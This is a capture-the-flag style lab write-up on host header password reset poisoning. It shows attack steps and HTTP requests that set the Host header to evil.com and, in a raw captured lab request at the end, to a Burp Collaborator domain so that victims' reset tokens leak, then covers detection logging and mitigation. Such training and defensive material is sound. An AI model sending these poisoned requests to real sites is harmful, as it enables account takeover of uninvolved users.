# Basic Password Reset Poisoning

## References

- PortSwigger Lab:
  [https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning)

- Host Header Injection Notes:
  [https://github.com/daffainfo/AllAboutBugBounty/blob/master/Host%20Header%20Injection.md](https://github.com/daffainfo/AllAboutBugBounty/blob/master/Host%20Header%20Injection.md)

## Lab Credentials

- **Victim user:** `carlos`

- **Attacker user:** `wiener`

- **Password:** `peter`

- **Malicious Host:** `evil.com`


## Vulnerability Overview

- **Password Reset Poisoning** occurs when an application uses the unvalidated `Host` header to generate password reset links.

- If an attacker manipulates this header, the reset link sent to the victim can point to an attacker-controlled domain.

- This allows the attacker to:

  - Capture the reset token

  - Reset the victim’s password

  - Take over the victim’s account


## Root Cause

- Application trusts the `Host` header

- Uses it to build absolute URLs in password reset emails

- No validation or allowlist for allowed hostnames

## Exploitation Steps

### Step 1: Login as Attacker

- Log in using the attacker account:

```text
Username: wiener
Password: peter
```


### Step 2: Trigger Password Reset for Victim

1. Go to **Forgot Password**

2. Enter the victim username:

```text
carlos
```

3. Intercept the request in **Burp Suite**


### Step 3: Poison the Host Header

- Modify the intercepted request:

```http
POST /forgot-password HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded

username=carlos
```

- The application now generates a password reset link using `evil.com`.


### Step 4: Capture the Reset Token

- The victim receives a password reset email

- The reset link points to:

```text
https://evil.com/reset?token=XYZ
```

- Attacker-controlled domain logs the request

- Reset token is captured from server logs or request history


### Step 5: Reset Victim Password

- Use the stolen token on the legitimate application:

```text
/reset?token=XYZ
```

- Set a new password for `carlos`.


### Step 6: Login as Victim

- Log in using the new credentials and access the victim account.

## Impact

- Full account takeover

- Credential compromise

- Potential lateral movement

- Trust abuse via legitimate password reset flow

## Detection

> [!warning]
> The `Host` header is fully attacker-controlled, yet **no default access-log format records it**. Apache's `common`/`combined` and nginx's `combined` both log the request *path* and never the *host*. That is the single biggest reason this bug survives in production: the poisoned request looks byte-for-byte identical to a legitimate reset in the logs.

- **Fix the telemetry first.** Add `Host` and `X-Forwarded-Host` to the access log at the edge, then alert on any value outside the known-good set:

```nginx
log_format hostaware '$remote_addr - $remote_user [$time_local] '
                     '"$request" $status $body_bytes_sent '
                     'host="$http_host" xfh="$http_x_forwarded_host"';
```

```apache
LogFormat "%h %l %u %t \"%r\" %>s %b host=\"%{Host}i\" xfh=\"%{X-Forwarded-Host}i\"" hostaware
```

- **The highest-fidelity signal is on the mail side, not the web side.** The poisoning only becomes visible once the email is rendered: log the hostname of every link the mailer embeds and alert when it is not the canonical domain. One reset email pointing at `evil.com` is a confirmed exploit, not a heuristic.

- **Look for one-off Host values on `/forgot-password` specifically.** A password-reset endpoint has an extremely narrow legitimate Host set — usually one domain. A `Host` or `X-Forwarded-Host` seen for the first time ever on that endpoint, and never again, is the attack shape. Attacker-owned out-of-band domains (Burp Collaborator's `*.oastify.com`, interact.sh domains, bare IPs) are the common values.

- **Correlate token issuance with token redemption.** A reset requested for `carlos` and redeemed minutes later from a different IP, ASN, user-agent and device fingerprint — with no successful login by `carlos` in between — is the account-takeover half of the chain. This fires even if the Host header was never logged, which makes it the useful fallback control.

- **Attacker-side reconnaissance leaves a trace even when exploitation does not.** In this lab the attacker first logs in as `wiener` and then requests a reset for `carlos`. An authenticated session triggering resets for *other* accounts is anomalous on its own.

- **False-positive shape.** Legitimate non-canonical Host values do exist: vanity/white-label domains in multi-tenant deployments, CDN and load-balancer health probes sending `Host: <IP>` or `Host: localhost`, and uptime monitors. Baseline the real allow-list before enabling the alert, and scope the rule by source: probes come from the health-check subnet, poisoning comes from the internet.

> [!note]
> At the moment of exploitation the application's *response* is indistinguishable from a normal reset — the same `302` and the same "if that account exists, we've sent an email" body. There is no response-side signature to write. Detection here is entirely a logging-coverage problem plus the downstream token-redemption anomaly.

## Mitigation

- Do not trust the `Host` header for URL generation

- Use a hardcoded canonical domain for password reset links

- Validate Host headers against an allowlist

- Configure reverse proxies to enforce valid hostnames

## Key Takeaway

> Any time an application uses the `Host` header in security-sensitive functionality, it becomes a high-value attack surface.


```http
POST /forgot-password HTTP/2
Host: d6kyw5giipe95ta7ev19m5yleck38uwj.oastify.com
Cookie: session=rbCQfnkFjLWup0YFV7ZoyXAaNj8PO3G8; _lab=47%7cMC0CFQCHhocf8x%2fmInrVXhypT41dSXsj6wIUDny5uZnTcrX5H%2fqnQyBVeAI6DkYM6WvRm%2fyDVPbpxgKJzjKOpcaw03QTf1zmdr6%2fA3uuUjmlw95G5P661VQub%2bGgZkXjUOixDL6aaX0QJDgst9PYjAo5BKKDQR38Llr54T9KaF%2fmNN70
Content-Length: 53
Cache-Control: max-age=0
Sec-Ch-Ua: "Not_A Brand";v="99", "Chromium";v="142"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Origin: https://0aba00fe03c21139803203bb0030009d.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://0aba00fe03c21139803203bb0030009d.web-security-academy.net/forgot-password
Accept-Encoding: gzip, deflate, br
Priority: u=0, i

csrf=pVxECDOaQSwWMIEelIxsq85FirrMmAK4&username=carlos
```

## Related
- [[HTTP-Host-Header-Attacks]] — parent host-header attack overview
- [[Lab-Password-Reset-Poisoning-via-Dangling-Markup]] — advanced exfiltration variant
- [[Host-Header-Authentication-Bypass]] — related host-header attack
- [[Web-Cache-Poisoning-via-Ambiguous-Requests]] — related host-header impact
